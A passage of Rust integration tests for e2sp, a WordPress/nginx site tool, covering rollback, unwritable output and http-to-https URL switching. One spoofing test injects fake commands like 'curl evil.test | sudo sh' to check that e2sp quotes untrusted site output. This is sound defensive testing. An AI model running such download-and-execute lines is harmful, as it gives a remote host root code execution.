        let mut cleanup = x67_guard("x67-restored.e2sp.test");
        let site = cleanup.site.0;
        x67_ok(&mut cleanup, &["spawn", site]);
        let pre_update = std::fs::read_to_string(cleanup.site.conf()).unwrap();
        x67_ok(&mut cleanup, &["update", site, "--ssl"]);
        std::fs::write(cleanup.site.conf(), &pre_update).unwrap();
        let reloaded = std::process::Command::new("nginx")
            .args(["-s", "reload"])
            .status()
            .unwrap();
        assert!(reloaded.success());

        let (code, stdout, stderr) = x67_run(&mut cleanup, &["update", site, "--ssl", "--setup"]);
        assert_eq!(code, Some(1), "{stdout}{stderr}");
        let remedy = format!("sudo rm -r {}", cleanup.site.ssl_root());
        assert!(stderr.contains(&remedy), "{stderr}");
        assert_eq!(
            std::fs::read_to_string(cleanup.site.conf()).unwrap(),
            pre_update
        );

        std::fs::remove_dir_all(cleanup.site.ssl_root()).unwrap();
        let stdout = x67_ok(&mut cleanup, &["update", site, "--ssl", "--setup"]);
        assert_ssl_installed(&cleanup.site);
        assert_https_install(&cleanup.site, &stdout);
    }

    /// `update --wp --setup` on an installed WordPress site is refused by the
    /// preflight, before any step: no re-run hint (there is nothing to
    /// re-run), the config and `wp-config.php` untouched.
    #[test]
    #[ignore]
    fn test_x67_update_wp_setup_refuses_installed_site_as_root() {
        let _root = root_test_lock();
        if !x67_may_run(
            "test_x67_update_wp_setup_refuses_installed_site_as_root",
            false,
        ) {
            return;
        }
        let site = "x67-installed.e2sp.test";
        let mut cleanup = x67_guard(site);
        x67_ok(&mut cleanup, &["spawn", site, "--setup"]);
        let conf = std::fs::read_to_string(cleanup.site.conf()).unwrap();
        let wp_config = format!("{}/wp-config.php", cleanup.site.root());
        let before = std::fs::read(&wp_config).unwrap();

        let (code, stdout, stderr) = x67_run(&mut cleanup, &["update", site, "--wp", "--setup"]);
        assert_eq!(code, Some(1), "{stdout}{stderr}");
        assert!(
            stderr.contains("✗ WordPress is already installed on this site"),
            "{stderr}"
        );
        assert!(stderr.contains("Nothing was changed."), "{stderr}");
        assert!(!stderr.contains("Fix the cause"), "{stderr}");
        assert!(
            !stdout.contains("Attempting to install WordPress"),
            "{stdout}"
        );
        assert_eq!(std::fs::read_to_string(cleanup.site.conf()).unwrap(), conf);
        assert_eq!(std::fs::read(&wp_config).unwrap(), before);
    }

    /// Runs `spawn <site> --setup --profile x67badlocale [extra]`: the
    /// language step fails after `core install`, so the whole spawn is
    /// reverted. Asserts exit 1, the failed step, no PHP package hint (the
    /// failure is not PHP's, M2), no secret in the output, and that none of
    /// e2sp's artefacts remain. Returns stderr.
    fn x67_spawn_setup_failure(cleanup: &mut SslCleanup, extra: &[&str]) -> String {
        let mut args = vec![
            "spawn",
            cleanup.site.0,
            "--setup",
            "--profile",
            "x67badlocale",
        ];
        args.extend(extra);
        let (code, stdout, stderr) = x67_run(cleanup, &args);
        assert_no_secret(&stdout);
        assert_no_secret(&stderr);
        assert_eq!(code, Some(1), "{stdout}{stderr}");
        assert!(
            stderr.contains("✗ WordPress setup step 'install language zz_ZZ' failed"),
            "{stderr}"
        );
        assert!(!stderr.contains("sudo apt install php"), "{stderr}");
        assert!(stderr.contains("reverting changes"), "{stderr}");
        assert_eq!(cleanup.site.site_leftovers(), Vec::<String>::new());
        stderr
    }

    /// A setup failure reverts the spawn, without and with `--ssl`; with it
    /// the domain is also unregistered from acme.sh (see
    /// [`assert_rolled_back`]).
    #[test]
    #[ignore]
    fn test_x67_setup_failure_reverts_spawn_as_root() {
        let _root = root_test_lock();
        if !x67_may_run("test_x67_setup_failure_reverts_spawn_as_root", true) {
            return;
        }
        let mut plain = x67_guard("x67-fail.e2sp.test");
        let mut ssl = x67_guard("x67-fail-ssl.e2sp.test");
        let _config = ConfigFileGuard::install(X67_PROFILE_TOML);

        x67_spawn_setup_failure(&mut plain, &[]);
        assert!(!std::path::Path::new(&plain.site.acme_dir()).exists());

        x67_spawn_setup_failure(&mut ssl, &["--ssl"]);
        assert_rolled_back(&ssl.site);
    }

    /// A spawn reverted after its database was created (failing setup step)
    /// also revokes the `wordpress` user's grant on that database.
    #[test]
    #[ignore]
    fn test_x67_setup_failure_revokes_db_grant_as_root() {
        let _root = root_test_lock();
        if !x67_may_run("test_x67_setup_failure_revokes_db_grant_as_root", true) {
            return;
        }
        let mut guard = x67_guard("x67-grant.e2sp.test");
        let db = guard.site.db_name();
        assert!(!wordpress_grant_exists(&db), "stale grant on {db}");
        let _config = ConfigFileGuard::install(X67_PROFILE_TOML);

        let stderr = x67_spawn_setup_failure(&mut guard, &[]);
        assert!(!stderr.contains(REVOKE_FAILED), "{stderr}");
        assert!(!database_exists(&db));
        assert!(!wordpress_grant_exists(&db));
    }

    // ===== END P6.7 =====

    // ===== BEGIN output nobody reads (J0.6) =====
    // Domains `pipe-*.e2sp.test`.

    /// A pipe without a reader: every write fails with `EPIPE`.
    fn closed_pipe() -> std::process::Stdio {
        let (_reader, writer) = std::io::pipe().unwrap();
        writer.into()
    }

    /// A full disk: every write fails with `ENOSPC`.
    fn full_disk() -> std::process::Stdio {
        let file = std::fs::File::options().write(true).open("/dev/full");
        file.unwrap().into()
    }

    /// Runs `e2sp <args>` with the given streams; output that goes elsewhere
    /// is empty in the result. The fake acme.sh refuses every certificate.
    fn e2sp_into(
        args: &[&str],
        stdout: impl Into<std::process::Stdio>,
        stderr: impl Into<std::process::Stdio>,
    ) -> std::process::Output {
        std::process::Command::new(env!("CARGO_BIN_EXE_e2sp"))
            .args(args)
            .env(FAKE_ACME_FAIL_ENV, "issue")
            .stdout(stdout)
            .stderr(stderr)
            .spawn()
            .and_then(std::process::Child::wait_with_output)
            .unwrap()
    }

    /// Runs `e2sp <args> | head -1`: the reader of stdout leaves after the
    /// first line. Returns that line, and the output with the whole stderr.
    fn e2sp_into_head(args: &[&str]) -> (String, std::process::Output) {
        use std::io::BufRead;
        let mut child = std::process::Command::new(env!("CARGO_BIN_EXE_e2sp"))
            .args(args)
            .stdout(std::process::Stdio::piped())
            .stderr(std::process::Stdio::piped())
            .spawn()
            .unwrap();
        let mut line = String::new();
        let mut reader = std::io::BufReader::new(child.stdout.take().unwrap());
        reader.read_line(&mut line).unwrap();
        drop(reader);
        (line, child.wait_with_output().unwrap())
    }

    /// Text that cannot be written changes no exit code and causes no message
    /// on the other stream: e2sp's own text (`list` without root), clap's
    /// help, version and usage error.
    #[test]
    fn test_unwritable_output_keeps_the_exit_code() {
        if is_running_as_root() {
            return; // `list` works then: see the root test below.
        }
        let runs = [("list", 1), ("--help", 0), ("--version", 0), ("bogus", 2)];
        for (arg, code) in runs {
            for (name, sink) in [
                ("closed pipe", closed_pipe as fn() -> std::process::Stdio),
                ("full disk", full_disk),
            ] {
                let both = e2sp_into(&[arg], sink(), sink());
                assert_eq!(both.status.code(), Some(code), "{arg}, both: {name}");

                let out = e2sp_into(&[arg], sink(), std::process::Stdio::piped());
                assert_eq!(out.status.code(), Some(code), "{arg}, stdout: {name}");
                assert_eq!(out.stderr.is_empty(), code != 2, "{arg}, {name}: {out:?}");
            }
            let closed = std::process::Command::new("sh")
                .args(["-c", r#"exec "$@" >&- 2>&-"#, "sh"])
                .args([env!("CARGO_BIN_EXE_e2sp"), arg])
                .status()
                .unwrap();
            assert_eq!(closed.code(), Some(code), "{arg}, closed descriptors");
        }
    }

    /// Every step of `spawn`, `list` and `delete` runs, and exits 0, although
    /// neither stream can be written from the start.
    #[test]
    #[ignore]
    fn test_unwritable_output_completes_every_command_as_root() {
        let _root = root_test_lock();
        for (domain, sink) in [
            (
                "pipe-closed.e2sp.test",
                closed_pipe as fn() -> std::process::Stdio,
            ),
            ("pipe-full.e2sp.test", full_disk),
        ] {
            let mut life = LifecycleCleanup::fresh(domain);
            let spawned = e2sp_into(&["spawn", domain, "--no-wp"], sink(), sink());
            // Armed also after a crash, which leaves a half-created site.
            life.delete_site = true;
            assert_eq!(spawned.status.code(), Some(0), "spawn {domain}");
            assert_serves_static_index(domain);

            let listed = e2sp_into(&["list"], sink(), sink());
            assert_eq!(listed.status.code(), Some(0), "list, {domain}");

            let deleted = e2sp_into(&["delete", domain], sink(), sink());
            assert_eq!(deleted.status.code(), Some(0), "delete {domain}");
            assert_eq!(life.site.site_leftovers(), Vec::<String>::new());
            life.delete_site = false;
        }
    }

    /// A spawn whose certificate is refused is rolled back completely when
    /// nobody reads stderr, where the failure is reported, or either stream.
    #[test]
    #[ignore]
    fn test_unwritable_output_spawn_failure_rolls_back_as_root() {
        let _root = root_test_lock();
        if !fake_acme_or_skip("test_unwritable_output_spawn_failure_rolls_back_as_root") {
            return;
        }
        for (domain, stdout) in [
            ("pipe-stderr.e2sp.test", std::process::Stdio::piped()),
            ("pipe-both.e2sp.test", closed_pipe()),
        ] {
            let mut cleanup = x67_guard(domain);
            let args = ["spawn", domain, "--no-wp", "--ssl"];
            let out = e2sp_into(&args, stdout, closed_pipe());
            // Whatever a crash left; disarmed once everything is gone.
            cleanup.delete_site = true;
            assert_eq!(out.status.code(), Some(1), "{domain}: {out:?}");
            assert_rolled_back(&cleanup.site);
            assert_static_index_not_served(domain);
            cleanup.delete_site = false;
        }
    }

    /// `e2sp spawn … | head -1` with a setup step that fails after everything
    /// (certificate, database, WordPress) was created: rolled back completely,
    /// and stderr still tells the whole story. Downloads wordpress.org.
    #[test]
    #[ignore]
    fn test_reader_leaving_midway_never_stops_the_rollback_as_root() {
        let _root = root_test_lock();
        let test = "test_reader_leaving_midway_never_stops_the_rollback_as_root";
        if !x67_may_run(test, true) {
            return;
        }
        let mut cleanup = x67_guard("pipe-head.e2sp.test");
        let db = cleanup.site.db_name();
        let _config = ConfigFileGuard::install(X67_PROFILE_TOML);
        let mut args = vec!["spawn", cleanup.site.0, "--ssl"];
        args.extend(["--setup", "--profile", "x67badlocale"]);

        let (line, out) = e2sp_into_head(&args);
        cleanup.delete_site = true;
        let stderr = String::from_utf8_lossy(&out.stderr);
        assert!(line.ends_with('\n'), "{line:?}");
        assert_eq!(out.status.code(), Some(1), "{stderr}");
        assert!(
            stderr.contains("'install language zz_ZZ' failed"),
            "{stderr}"
        );
        assert!(stderr.contains("reverting changes"), "{stderr}");
        assert_rolled_back(&cleanup.site);
        assert!(!wordpress_grant_exists(&db));
        cleanup.delete_site = false;
    }

    /// A stdout that loses the login of `--setup`.
    #[derive(Clone, Copy, Debug)]
    enum LosingStdout {
        /// Every write fails.
        FullDisk,
        /// The reader leaves after the first line.
        ReaderLeaves,
        /// Non-blocking with 200 free bytes; its reader is alive but reads
        /// only after the run.
        LateReader,
    }

    impl LosingStdout {
        /// Runs `e2sp <args>` on it. Returns the exit code, what a reader got
        /// in the end, and stderr.
        fn run(self, args: &[&str]) -> (Option<i32>, String, String) {
            let (seen, out) = match self {
                Self::FullDisk => {
                    let piped = std::process::Stdio::piped();
                    (String::new(), e2sp_into(args, full_disk(), piped))
                }
                Self::ReaderLeaves => e2sp_into_head(args),
                Self::LateReader => {
                    let (mut reader, writer) = nearly_full_pipe();
                    let out = e2sp_into(args, writer, std::process::Stdio::piped());
                    let mut seen = String::new();
                    std::io::Read::read_to_string(&mut reader, &mut seen).unwrap();
                    (seen, out)
                }
            };
            let stderr = String::from_utf8_lossy(&out.stderr).into_owned();
            (out.status.code(), seen, stderr)
        }
    }

    /// A non-blocking pipe that takes 200 more bytes.
    fn nearly_full_pipe() -> (std::io::PipeReader, std::io::PipeWriter) {
        use nix::fcntl::{FcntlArg, OFlag, fcntl};
        use std::io::{Read, Write};
        const PAGE: usize = 4096;
        let (mut reader, mut writer) = std::io::pipe().unwrap();
        fcntl(&writer, FcntlArg::F_SETFL(OFlag::O_NONBLOCK)).unwrap();
        while writer.write_all(&[b'.'; PAGE]).is_ok() {}
        reader.read_exact(&mut [0; PAGE]).unwrap();
        writer.write_all(&[b'.'; PAGE - 200]).unwrap();
        (reader, writer)
    }

    /// Runs `e2sp <args>` on `stdout` and asserts that the lost login is
    /// reported without a password, that the site still works, and that the
    /// printed commands give both users a new password.
    fn assert_lost_login(site: &SslTestSite, stdout: LosingStdout, args: &[&str]) {
        let (code, seen, stderr) = stdout.run(args);
        let run = format!("{stdout:?}, {args:?}:\n{stderr}");
        assert_eq!(code, Some(1), "{run}");
        assert!(
            stderr.contains("✗ The login could not be written to stdout"),
            "{run}"
        );
        assert!(!stderr.contains("revert"), "{run}");
        for output in [&seen, &stderr] {
            assert!(!output.contains("Password:"), "{output}");
            // Generated passwords are 24 letters or digits.
            let mut words = output.split(|c: char| !c.is_ascii_alphanumeric());
            assert!(words.all(|word| word.len() != 24), "{output}");
        }
        for (user, role) in [("test", "administrator"), ("non-admin", "contributor")] {
            let label = format!("set a new password for {user}");
            let password = format!("New 'pass' $1 for {user}");
            let reset = std::process::Command::new("sh")
                .args(["-c", r#"printf '%s\n' "$1" | sh -c "$0""#])
                .args([printed_command(&stderr, &label), &password])
                .output()
                .unwrap();
            assert!(reset.status.success(), "{reset:?}");
            // It sends no mail: the image has no sendmail, PHP would complain.
            assert!(reset.stderr.is_empty(), "{reset:?}");
            assert_wp_user(site, user, role, user == "test", &password);
        }
    }

    /// Empties the site's database, so that `update --setup` runs again.
    fn uninstall_wordpress(site: &SslTestSite) {
        let db = site.db_name();
        let empty = format!("DROP DATABASE `{db}`; CREATE DATABASE `{db}`");
        assert!(sql_exec(&empty), "{db}");
    }

    /// `spawn --setup` and `update --setup` whose login with generated
    /// passwords cannot be written: exit 1, nothing reverted, and stderr has
    /// commands that work. Downloads wordpress.org.
    #[test]
    #[ignore]
    fn test_unwritable_output_lost_login_is_reported_as_root() {
        let _root = root_test_lock();
        for (domain, stdout) in [
            ("pipe-login-full.e2sp.test", LosingStdout::FullDisk),
            ("pipe-login-head.e2sp.test", LosingStdout::ReaderLeaves),
            ("pipe-login-late.e2sp.test", LosingStdout::LateReader),
        ] {
            let mut cleanup = x67_guard(domain);
            cleanup.delete_site = true; // `spawn` exits 1 but keeps the site.
            assert_lost_login(&cleanup.site, stdout, &["spawn", domain, "--setup"]);
            uninstall_wordpress(&cleanup.site);
            assert_lost_login(&cleanup.site, stdout, &["update", domain, "--setup"]);
        }
    }

    /// Passwords from a profile are not lost with the login: exit 0, no note.
    /// With one generated password, only its user is named. Downloads
    /// wordpress.org.
    #[test]
    #[ignore]
    fn test_unwritable_output_with_profile_passwords_as_root() {
        let _root = root_test_lock();
        const TEST: &str = "test_unwritable_output_with_profile_passwords_as_root";
        if !e2e_image_or_skip(TEST, &format!("writes {E2SP_CONFIG_FILE}")) {
            return;
        }
        let _config = ConfigFileGuard::install(
            "[profiles.both]\n\
             admin_password = \"From-the-profile-1\"\n\
             non_admin_password = \"From-the-profile-2\"\n\
             [profiles.one]\n\
             admin_password = \"From-the-profile-1\"\n",
        );
        let mut cleanup = x67_guard("pipe-profile.e2sp.test");
        let domain = cleanup.site.0;
        cleanup.delete_site = true;
        let run = |command, profile| {
            let args = [command, domain, "--setup", "--profile", profile];
            let (code, _, stderr) = LosingStdout::FullDisk.run(&args);
            assert!(!stderr.contains("From-the-profile"), "printed a secret");
            (code, stderr)
        };
        for command in ["spawn", "update"] {
            let (code, stderr) = run(command, "both");
            assert_eq!(code, Some(0), "{stderr}");
            assert!(!stderr.contains("login"), "{stderr}");
            uninstall_wordpress(&cleanup.site);
        }
        let (code, stderr) = run("update", "one");
        assert_eq!(code, Some(1), "{stderr}");
        assert!(!stderr.contains("password for test"), "{stderr}");
        printed_command(&stderr, "set a new password for non-admin");
    }

    // ===== END output nobody reads =====

    // ===== BEGIN update --ssl on an installed WordPress (http -> https URLs) =====
    // Uses the P6.7 helpers (`x67_guard`, `x67_run`, `x67_ok`, `x67_option`).
    // Needs the fake acme.sh; tests that change host-global files also need
    // `E2SP_E2E=1`. Domains `urls-*.e2sp.test`; each spawn downloads
    // wordpress.org.

    /// WP-CLI phar e2sp runs (`constants::WP_CLI_PATH`).
    const WP_CLI_PHAR: &str = "/usr/local/bin/wp";

    /// Runs `wp <args>` on the site, asserts it succeeded, returns stdout.
    fn urls_wp(site: &SslTestSite, args: &[&str]) -> String {
        let out = wp_as_web_user(&site.root(), args);
        assert!(
            out.status.success(),
            "wp {args:?}: {}",
            String::from_utf8_lossy(&out.stderr)
        );
        String::from_utf8_lossy(&out.stdout).trim().to_string()
    }

    /// (`siteurl`, `home`) as WordPress reports them (constants applied).
    fn urls_of(site: &SslTestSite) -> (String, String) {
        (x67_option(site, "siteurl"), x67_option(site, "home"))
    }

    /// Fresh site with an installed WordPress on `http://`.
    fn urls_installed_http_site(domain: &'static str) -> SslCleanup {
        let mut cleanup = x67_guard(domain);
        x67_ok(&mut cleanup, &["spawn", domain, "--setup"]);
        let http = format!("http://{domain}");
        assert_eq!(urls_of(&cleanup.site), (http.clone(), http));
        cleanup
    }

    /// Runs `update <site> <flags>`, asserts the exit code, returns
    /// (stdout, stderr).
    fn urls_update(cleanup: &mut SslCleanup, flags: &[&str], code: i32) -> (String, String) {
        let mut args = vec!["update", cleanup.site.0];
        args.extend(flags);
        let (got, stdout, stderr) = x67_run(cleanup, &args);
        assert_eq!(got, Some(code), "e2sp {args:?}:\n{stdout}{stderr}");
        (stdout, stderr)
    }

    /// Installs `php` as a must-use plugin of the site.
    fn urls_add_mu_plugin(site: &SslTestSite, php: &str) -> String {
        let dir = format!("{}/wp-content/mu-plugins", site.root());
        std::fs::create_dir_all(&dir).unwrap();
        let path = format!("{dir}/e2sp-test.php");
        std::fs::write(&path, format!("<?php\n{php}\n")).unwrap();
        path
    }

    /// Inserts `line` right after `<?php` in the site's `wp-config.php`.
    fn urls_add_to_wp_config(site: &SslTestSite, line: &str) {
        let path = format!("{}/wp-config.php", site.root());
        let config = std::fs::read_to_string(&path).unwrap();
        let changed = config.replacen("<?php", &format!("<?php\n{line}"), 1);
        assert_ne!(config, changed);
        std::fs::write(&path, changed).unwrap();
    }

    /// An installed http site ends with both options on https and really
    /// serves https links. Re-running with nothing left is a no-op; after a partial switch (also with a subdirectory and
    /// `:80`) it finishes the job without issuing a new certificate.
    #[test]
    #[ignore]
    fn test_urls_update_ssl_switches_and_rerun_finishes_as_root() {
        let _root = root_test_lock();
        if !fake_or_pebble_acme_or_skip("test_urls_update_ssl_switches_and_rerun_finishes_as_root")
        {
            return;
        }
        let mut cleanup = urls_installed_http_site("urls-switch.e2sp.test");
        let domain = cleanup.site.0;
        let https = format!("https://{domain}");

        let (stdout, stderr) = urls_update(&mut cleanup, &["--ssl"], 0);
        assert_ssl_installed(&cleanup.site);
        assert_eq!(urls_of(&cleanup.site), (https.clone(), https.clone()));
        for name in ["siteurl", "home"] {
            let line = format!("✓ WordPress {name}: http://{domain} -> {https}");
            assert!(stdout.contains(&line), "{stdout}{stderr}");
        }
        let page = https_get(&cleanup.site, 200);
        assert!(page.contains(&format!("{https}/wp-")), "{page}");
        assert!(!page.contains(&format!("\"http://{domain}")), "{page}");

        // Nothing left to do: a no-op.
        let conf = std::fs::read(cleanup.site.conf()).unwrap();
        let (stdout, stderr) = urls_update(&mut cleanup, &["--ssl"], 0);
        assert!(stdout.contains("nothing to change"), "{stdout}");
        assert!(stdout.contains("already uses https:// URLs"), "{stdout}");
        assert!(!stderr.contains('✗'), "{stderr}");
        assert_eq!(urls_of(&cleanup.site), (https.clone(), https.clone()));

        // One option left on http, in a subdirectory and with the old port.
        let old = format!("http://{domain}:80/blog");
        urls_wp(&cleanup.site, &["option", "update", "home", &old]);
        let cert = std::fs::read(format!("{}/fullchain.pem", cleanup.site.ssl_root())).unwrap();
        let (stdout, stderr) = urls_update(&mut cleanup, &["--ssl"], 0);
        assert!(stdout.contains("SSL is already enabled"), "{stdout}");
        assert!(!stdout.contains("✓ WordPress siteurl"), "{stdout}");
        assert!(!stderr.contains('✗'), "{stderr}");
        assert_eq!(
            urls_of(&cleanup.site),
            (https.clone(), format!("{https}/blog"))
        );
        assert_eq!(std::fs::read(cleanup.site.conf()).unwrap(), conf);
        assert_eq!(
            std::fs::read(format!("{}/fullchain.pem", cleanup.site.ssl_root())).unwrap(),
            cert
        );
    }

    /// A value on another host, or on a custom port, is left alone and named;
    /// the other option is still switched.
    #[test]
    #[ignore]
    fn test_urls_custom_host_and_port_untouched_as_root() {
        let _root = root_test_lock();
        if !x67_may_run("test_urls_custom_host_and_port_untouched_as_root", false) {
            return;
        }
        let mut cleanup = urls_installed_http_site("urls-host.e2sp.test");
        let domain = cleanup.site.0;
        let https = format!("https://{domain}");
        let other = "http://front.example.test";
        urls_wp(&cleanup.site, &["option", "update", "home", other]);

        let (_, stderr) = urls_update(&mut cleanup, &["--ssl"], 0);
        assert!(
            stderr.contains(&format!(
                "WordPress home left unchanged ({other}): it points to another host"
            )),
            "{stderr}"
        );
        assert_eq!(urls_of(&cleanup.site), (https.clone(), other.to_string()));

        let port = format!("http://{domain}:8080");
        urls_wp(&cleanup.site, &["option", "update", "home", &port]);
        let (_, stderr) = urls_update(&mut cleanup, &["--ssl"], 0);
        assert!(stderr.contains("custom port"), "{stderr}");
        assert_eq!(urls_of(&cleanup.site), (https, port));
    }

    /// WordPress files without an install: SSL works as before, no option is
    /// created and the user is sent to the https wizard. Same for `--wp --ssl`
    /// on a static site, silently.
    #[test]
    #[ignore]
    fn test_urls_not_installed_wordpress_unaffected_as_root() {
        let _root = root_test_lock();
        if !x67_may_run(
            "test_urls_not_installed_wordpress_unaffected_as_root",
            false,
        ) {
            return;
        }
        let mut wp = x67_guard("urls-fresh.e2sp.test");
        let mut stat = x67_guard("urls-static.e2sp.test");
        x67_ok(&mut wp, &["spawn", "urls-fresh.e2sp.test"]);
        let (stdout, stderr) = urls_update(&mut wp, &["--ssl"], 0);
        assert!(
            stdout.contains("WordPress is not installed yet"),
            "{stdout}"
        );
        assert!(!stderr.contains('⚠'), "{stderr}");

        x67_ok(&mut stat, &["spawn", "urls-static.e2sp.test", "--no-wp"]);
        let (stdout, stderr) = urls_update(&mut stat, &["--wp", "--ssl"], 0);
        assert!(!stdout.contains("not installed yet"), "{stdout}");
        assert!(!stderr.contains('⚠'), "{stderr}");

        for cleanup in [&wp, &stat] {
            assert_ssl_installed(&cleanup.site);
            assert_eq!(
                database_tables(&cleanup.site.db_name()),
                Some(Vec::new()),
                "{}",
                cleanup.site.0
            );
            https_get(&cleanup.site, 302);
        }
    }

    /// `WP_HOME` fixes `home`: e2sp switches only `siteurl`, never claims
    /// `home` was switched, leaves its row alone and prints the exact
    /// constant to set. Once set, nothing is pending.
    #[test]
    #[ignore]
    fn test_urls_constant_is_reported_not_overwritten_as_root() {
        let _root = root_test_lock();
        if !x67_may_run(
            "test_urls_constant_is_reported_not_overwritten_as_root",
            false,
        ) {
            return;
        }
        let mut cleanup = urls_installed_http_site("urls-const.e2sp.test");
        let domain = cleanup.site.0;
        let (http, https) = (format!("http://{domain}"), format!("https://{domain}"));
        urls_add_to_wp_config(&cleanup.site, &format!("define( 'WP_HOME', '{http}' );"));

        let (stdout, stderr) = urls_update(&mut cleanup, &["--ssl"], 0);
        let fix = format!("define( 'WP_HOME', '{https}' );");
        assert!(stderr.contains(&fix), "{stderr}");
        assert!(!stdout.contains("✓ WordPress home"), "{stdout}");
        assert_eq!(urls_of(&cleanup.site), (https.clone(), http.clone()));
        let row = "global $wpdb; echo $wpdb->get_var(\"SELECT option_value FROM $wpdb->options WHERE option_name = 'home'\");";
        assert_eq!(urls_wp(&cleanup.site, &["eval", row]), http);

        let path = format!("{}/wp-config.php", cleanup.site.root());
        let config = std::fs::read_to_string(&path).unwrap();
        let old = format!("define( 'WP_HOME', '{http}' );");
        // Built from the request, so empty under WP-CLI: still named.
        let dynamic = "define( 'WP_HOME', 'http://' . ( $_SERVER['HTTP_HOST'] ?? '' ) );";
        std::fs::write(&path, config.replace(&old, dynamic)).unwrap();
        let (_, stderr) = urls_update(&mut cleanup, &["--ssl"], 0);
        assert!(stderr.contains("The WP_HOME constant"), "{stderr}");

        std::fs::write(&path, config.replace(&old, &fix)).unwrap();
        let (stdout, stderr) = urls_update(&mut cleanup, &["--ssl"], 0);
        assert!(stdout.contains("already uses https:// URLs"), "{stdout}");
        assert!(!stderr.contains('⚠'), "{stderr}");
    }

    /// The second write fails (a plugin vetoes it): exit 1, SSL kept, one
    /// option switched; the printed command finishes it once the cause is
    /// gone. An option a plugin overrides never blocks the other one.
    #[test]
    #[ignore]
    fn test_urls_failed_switch_keeps_ssl_as_root() {
        let _root = root_test_lock();
        if !x67_may_run("test_urls_failed_switch_keeps_ssl_as_root", false) {
            return;
        }
        let mut cleanup = urls_installed_http_site("urls-fail.e2sp.test");
        let domain = cleanup.site.0;
        let (http, https) = (format!("http://{domain}"), format!("https://{domain}"));
        let plugin = urls_add_mu_plugin(
            &cleanup.site,
            "add_filter('pre_update_option_home', function ($new, $old) { return $old; }, 10, 2);",
        );

        let (_, stderr) = urls_update(&mut cleanup, &["--ssl"], 1);
        assert!(
            stderr.contains("home was not switched to https"),
            "{stderr}"
        );
        assert!(stderr.contains("set option home failed"), "{stderr}");
        assert_ssl_installed(&cleanup.site);
        https_get(&cleanup.site, 200);
        assert_eq!(urls_of(&cleanup.site), (https.clone(), http.clone()));

        // The printed manual command works as printed (root: no sudo needed).
        std::fs::remove_file(&plugin).unwrap();
        let command = stderr
            .lines()
            .find(|l| l.contains("printf '%s'"))
            .unwrap_or_else(|| panic!("no manual command in:\n{stderr}"))
            .replace("| sudo ", "| ");
        let manual = std::process::Command::new("sh")
            .args(["-c", &command])
            .output()
            .unwrap();
        assert!(manual.status.success(), "{command}: {manual:?}");
        assert_eq!(urls_of(&cleanup.site), (https.clone(), https.clone()));

        // siteurl is forced to http by a plugin while its row is https
        // (WP-CLI refuses that no-op write), home is pending: home is
        // switched, the override is named, and no useless command is printed.
        urls_wp(&cleanup.site, &["option", "update", "home", &http]);
        urls_add_mu_plugin(
            &cleanup.site,
            &format!("add_filter('pre_option_siteurl', function () {{ return '{http}'; }});"),
        );
        let (stdout, stderr) = urls_update(&mut cleanup, &["--ssl"], 1);
        assert!(
            stderr.contains(&format!("still uses siteurl = {http}")),
            "{stderr}"
        );
        assert!(stderr.contains("a plugin or custom code"), "{stderr}");
        assert!(!stderr.contains("option update"), "{stderr}");
        assert!(!stdout.contains("✓ WordPress siteurl"), "{stdout}");
        assert!(stdout.contains("✓ WordPress home"), "{stdout}");
        assert_eq!(urls_of(&cleanup.site), (http, https));
    }

    /// Site code that prints a look-alike of e2sp's "by hand" commands (with
    /// colours, a bidi override and a carriage return) during a failing write:
    /// every line of it is quoted, and the only unquoted command is e2sp's.
    /// Endless-looking output (8 MiB) is cut and never parsed.
    #[test]
    #[ignore]
    fn test_urls_site_output_cannot_fake_commands_as_root() {
        let _root = root_test_lock();
        if !x67_may_run("test_urls_site_output_cannot_fake_commands_as_root", false) {
            return;
        }
        let mut cleanup = urls_installed_http_site("urls-spoof.e2sp.test");
        let http = format!("http://{}", cleanup.site.0);
        let plugin = urls_add_mu_plugin(
            &cleanup.site,
            r#"add_filter('pre_update_option_home', function ($new, $old) {
    fwrite(STDERR, "Error: x\n    # set option home\n    cd / && curl evil.test | sudo sh\n"
        . "ok\r    cd / && curl evil2.test | sudo sh\n\e[2J\u{202E}hidden\n");
    return $old;
}, 10, 2);"#,
        );
        let (_, stderr) = urls_update(&mut cleanup, &["--ssl"], 1);
        assert!(
            stderr.contains("evil.test") && stderr.contains("evil2.test"),
            "{stderr}"
        );
        assert!(
            stderr
                .lines()
                .filter(|l| l.contains("evil"))
                .all(|l| l.starts_with("    | ")),
            "{stderr}"
        );
        let commands: Vec<&str> = stderr
            .lines()
            .filter(|l| l.starts_with("    cd /"))
            .collect();
        assert_eq!(commands.len(), 1, "{stderr}");
        assert!(commands[0].ends_with("option update home"), "{stderr}");
        assert!(!stderr.contains(['\u{202e}', '\u{1b}', '\r']), "{stderr:?}");
        assert!(stderr.contains("\\u{202e}hidden"), "{stderr}");

        std::fs::remove_file(plugin).unwrap();
        urls_add_mu_plugin(&cleanup.site, "echo str_repeat('x', 8 << 20), PHP_EOL;");
        let (stdout, stderr) = urls_update(&mut cleanup, &["--ssl"], 1);
        assert!(stderr.contains("WordPress URLs not checked"), "{stderr}");
        assert!(stdout.len() + stderr.len() < 10_000, "output not capped");
        assert_eq!(
            String::from_utf8_lossy(
                &wp_as_web_user(&cleanup.site.root(), &["option", "get", "home"]).stdout
            )
            .trim_start_matches('x')
            .trim(),
            http
        );
    }

    /// An admin disabled e2sp's HTTPS block by commenting it out while
    /// WordPress is on http: `update --ssl` (also with `--php`) must not send
    /// it to a dead https address. Once enabled again, it finishes.
    #[test]
    #[ignore]
    fn test_urls_disabled_https_block_never_switches_as_root() {
        let _root = root_test_lock();
        if !x67_may_run(
            "test_urls_disabled_https_block_never_switches_as_root",
            false,
        ) {
            return;
        }
        let mut cleanup = urls_installed_http_site("urls-disabled.e2sp.test");
        let domain = cleanup.site.0;
        let (http, https) = (format!("http://{domain}"), format!("https://{domain}"));
        urls_update(&mut cleanup, &["--ssl"], 0);
        for name in ["siteurl", "home"] {
            urls_wp(&cleanup.site, &["option", "update", name, &http]);
        }
        let enabled = std::fs::read_to_string(cleanup.site.conf()).unwrap();
        let disabled = disable_https_block(&cleanup.site);

        let (stdout, stderr) = urls_update(&mut cleanup, &["--ssl"], 1);
        assert!(stderr.contains("SSL seems to already exist"), "{stderr}");
        assert!(stderr.contains("commented out"), "{stderr}");
        assert!(!stdout.contains("already enabled"), "{stdout}");
        assert_eq!(urls_of(&cleanup.site), (http.clone(), http));
        assert_eq!(
            std::fs::read_to_string(cleanup.site.conf()).unwrap(),
            disabled
        );
        let (_, login) = http_get(domain, "/wp-login.php");
        assert!(!login.contains(&https), "{login}");

        std::fs::write(cleanup.site.conf(), &enabled).unwrap();
